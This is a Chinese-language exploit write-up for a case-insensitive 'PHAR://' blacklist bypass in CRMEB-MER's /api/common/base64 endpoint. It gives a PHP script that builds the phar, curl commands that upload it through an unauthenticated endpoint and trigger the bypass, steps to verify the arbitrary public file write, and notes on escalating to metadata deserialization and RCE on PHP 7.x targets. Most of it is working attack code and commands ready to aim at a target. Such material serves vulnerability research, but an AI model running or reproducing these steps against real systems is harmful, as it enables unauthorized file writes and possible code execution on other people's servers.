# CRMEB-MER /api/common/base64 —— phar:// 黑名单大小写绕过

## 结论（先看边界）
- **成立**：`checkSuffix()` 用大小写敏感的 `strpos($url,'phar://')` 拦黑名单，`PHAR://`（以及 `Phar://`）可绕过；PHP 流包装器名大小写不敏感，`put_image()` 的 `readfile()` 会进入 phar 流分支。
- **成立**：服务端**真实打开了攻击者上传的 phar**，读出内部条目并写入公共目录 `/uploads/qrcode/<epoch>.png`，匿名可下载（md5 与内部条目一致）。
- **未成立（本目标）**：对象注入 / RCE。目标 PHP 8.0.30，PHP 8.0 起 phar metadata 不再自动反序列化（UPGRADING 明示），且该链路只 `readfile`、从不调用 `Phar::getMetadata()`。本机 PHP 8.1 双进程 canary 已证：流读取不触发 `__wakeup`，只有显式 `getMetadata()` 才触发。
- **若站点是 PHP 7.x**：同一绕过即可把「服务端解析验证者 phar」升级为 metadata 反序列化链（本条即为该方向的可落地前半段）。
- 同链路还有 CVE-2024-6944 所需的「可控文件落地」前提（本接口的 `/api/upload/video` 零鉴权把 phar 字节原样写进 `/uploads`）。

## 前置条件
1. 目标可达；本环境用 `curl --noproxy '*' --resolve <域名>:443:<源站IP>` 直连，避免平台代理造成假阴性/假阳性。
2. 无需任何账号 / Cookie / X-Token。
3. 本地有 `php` CLI（`-d phar.readonly=0`）用于构造 phar。
4. 目标存在免登录上传端点 `/api/upload/video`（或 `/api/upload/image`）可把任意字节落到公共 `/uploads`。

## 一、构造 phar
`build_phar.php`：
```php
<?php
// php -d phar.readonly=0 build_phar.php
$out = __DIR__ . '/phar_png.mp4';
@unlink($out);
$p = new Phar($out);
$p->startBuffering();
// 内部条目：任意可辨认内容，后用 md5 对账
$p->addFromString('a.png', base64_decode(
  'iVBORw0KGgoAAAANSUhEUgAAAEAAAABACAYAAACqaXHeAAAAP0lEQVR42u3OMQEAAAgDoJnc6BpjDyRgUrWbAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA4N8AmPUBAaXlVYUAAAAASUVORK5CYII='
)); // 本目标实测内部条目 69B, md5 d1d809dd1cac8075d1122b4109cff54c
$p->setStub("<?php __HALT_COMPILER(); ?>");
// PHP 7.x 目标想打反序列化时再加：
// class WakeCanary { public function __wakeup(){ /* ... */ } }
// $p->setMetadata(new WakeCanary());
$p->stopBuffering();
echo "built: $out\n";
```
说明：phar 必须以 `__HALT_COMPILER();` 收尾；`setMetadata()` 只在 PHP < 8.0 目标上才有自动反序列化价值。

## 二、把 phar 落到公共目录（零凭据）
```bash
curl -sS --noproxy '*' \
  -F 'file=@phar_png.mp4;filename=x.mp4' \
  'https://<TARGET>/api/upload/video'
```
期望：`HTTP 200 {"status":200,"message":"success","data":{"src":"https://<TARGET>/uploads/0/media/<YYYYMMDD>/<md5>.mp4","attachment_id":...}}`
记下 `data.src` 的 `/uploads/0/media/<date>/<md5>.mp4`。

## 三、小写对照（黑名单命中）
```bash
curl -sS --noproxy '*' \
  -d 'image=phar://uploads/0/media/<date>/<md5>.mp4/a.png' \
  'https://<TARGET>/api/common/base64'
```
期望：`{"status":400,"message":"操作失败"}` —— 证明 `checkSuffix()` 的 `strpos(...,'phar://')` 生效（厂商有热修，但大小写敏感）。

## 四、大写绕过（关键在路径）
```bash
curl -sS --noproxy '*' -D - \
  -d 'image=PHAR://public/uploads/0/media/<date>/<md5>.mp4/a.png' \
  'https://<TARGET>/api/common/base64'
```
- 响应：`{"status":200,"message":"success","data":{"code":"","image":false}}`
- 要点：CRMEB 的 CWD 是**项目根**，静态目录在 `public/` 下，因此相对路径必须写成 `public/uploads/...`（直接写 `uploads/...` 会解析不到）。走绝对路径亦可。
- 用响应头 `date` 的 epoch 作为输出文件名（`put_image()` 用 `time()` 命名）。

## 五、判据（必须回读对账）
```bash
curl -sS --noproxy '*' -o got.png 'https://<TARGET>/uploads/qrcode/<epoch>.png'
md5sum got.png
```
`HTTP 200` + `content-type: image/png` + md5 == phar 内部条目 `a.png` → **服务端确实解析了验证者 phar 并把内部文件写进公共目录**。

## 六、正控（排除「只是联网取图」）
```bash
curl -sS --noproxy '*' \
  -d 'image=http://127.0.0.1/uploads/0/media/<date>/<md5>.mp4' \
  'https://<TARGET>/api/common/base64'
```
返回 `data:image/...;base64,...`，解码后大小/md5 与服务器上的 phar 一致 → `image_to_base64()` 的 `is_file(public_path().$url['path'])` 分支按**本地磁盘路径**读文件，host 被忽略。

## 失败时的常见原因
- 仍然用小写 `phar://` → 被 `strpos` 黑名单拦，返回 400「操作失败」。
- 路径少了 `public/`、日期目录或 md5 文件名不对 → 返回 200 但 `image:false` 且 `/uploads/qrcode` 下无新文件。
- 上传端点对内容/MIME 有校验，phar 字节落不了地（换无内容校验的 video 端点）。
- 本机有 HTTP 代理 → 请求被改写/按 Host 分流，必须 `--noproxy '*'`，必要时 `--resolve` 直连源站 IP。
- PHP 8.0+：别期待 metadata `__wakeup` 触发；能证明的是服务端解析 phar + 任意文件写入公共目录。
